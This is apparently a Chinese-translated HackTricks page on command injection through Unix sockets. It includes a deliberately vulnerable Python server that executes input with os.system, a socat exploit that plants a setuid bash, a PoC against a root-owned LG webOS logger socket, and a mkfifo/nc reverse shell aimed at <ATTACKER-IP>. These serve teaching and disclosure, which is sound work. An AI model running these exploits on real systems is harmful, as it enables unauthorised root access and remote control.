# <span class="translation-source-anchor" id="socket-command-injection"></span>套接字命令注入

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="使用-python-的-socket-绑定示例"></span><span class="translation-source-anchor" id="socket-binding-example-with-python"></span>使用 Python 的套接字绑定示例

在下面的示例中，会**创建一个 Unix 套接字**（`/tmp/socket_test.s`），并且所有**接收到的内容**都会由 `os.system` **执行**。我知道你不会在实际环境中找到这种情况，但这个示例的目的是展示使用 Unix 套接字的代码是什么样的，以及如何在最糟糕的情况下处理输入。

```python:s.py
import socket
import os, os.path
import time
from collections import deque

if os.path.exists("/tmp/socket_test.s"):
  os.remove("/tmp/socket_test.s")

server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
server.bind("/tmp/socket_test.s")
os.system("chmod o+w /tmp/socket_test.s")
while True:
  server.listen(1)
  conn, addr = server.accept()
  datagram = conn.recv(1024)
  if datagram:
    print(datagram)
    os.system(datagram)
    conn.close()
```

**使用 Python 执行**代码：`python s.py`，并**检查 socket 正在如何监听**：

```python
netstat -a -p --unix | grep "socket_test"
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
unix  2      [ ACC ]     STREAM     LISTENING     901181   132748/python        /tmp/socket_test.s
```

**漏洞利用**

```python
echo "cp /bin/bash /tmp/bash; chmod +s /tmp/bash; chmod +x /tmp/bash;" | socat - UNIX-CLIENT:/tmp/socket_test.s
```

## <span class="translation-source-anchor" id="case-study-root-owned-unix-socket-signal-triggered-escalation-lg-webos"></span>案例研究：通过信号触发的 root 拥有 UNIX 套接字提权（LG webOS）

一些特权守护进程会公开由 root 拥有的 UNIX 套接字，该套接字接受不可信输入，并将特权操作与线程 ID 和信号关联起来。如果协议允许非特权客户端影响要指定的原生线程，你或许就能触发特权代码路径并实现提权。<sup>[[1]](#references)[[2]](#references)</sup>

主要的分析文章和披露描述了以下过程。<sup>[[1]](#references)[[2]](#references)</sup>

观察到的模式：
- 连接到由 root 拥有的套接字（例如 /tmp/remotelogger）。
- 创建一个线程并获取其原生线程 ID（TID）。
- 将 TID（打包后）和填充数据作为请求发送；接收确认。
- 向该 TID 发送特定信号，以触发特权行为。

下面精简的 PoC 反映了这一过程。<sup>[[1]](#references)[[2]](#references)</sup>
最简 PoC 示意：

```python
import socket, struct, os, threading, time
# Spawn a thread so we have a TID we can signal
th = threading.Thread(target=time.sleep, args=(600,)); th.start()
tid = th.native_id  # Python >=3.8
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/tmp/remotelogger")
s.sendall(struct.pack('<L', tid) + b'A'*0x80)
s.recv(4)  # sync
os.kill(tid, 4)  # deliver SIGILL (example from the case)
```

要将其转换为 root shell，可以使用一个简单的命名管道 + nc 模式。<sup>[[2]](#references)</sup>

```bash
rm -f /tmp/f; mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc <ATTACKER-IP> 23231 > /tmp/f
```

注意：
- 此类漏洞源于信任由非特权客户端状态（TID）派生的值，并将其绑定到特权信号处理程序或逻辑。<sup>[[1]](#references)</sup>
- 通过在套接字上强制执行凭据验证、验证消息格式，并将特权操作与外部提供的线程标识符解耦来加强防护。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [为了好玩而越狱 webOS（纯属好玩）](https://ut.buglloc.com/2025/01/webos-jailbreak/)
- [2] [LG WebOS 电视路径遍历、身份验证绕过和设备完全接管（SSD 披露）](https://ssd-disclosure.com/lg-webos-tv-path-traversal-authentication-bypass-and-full-device-takeover/)

{{#include ../../banners/hacktricks-training.md}}
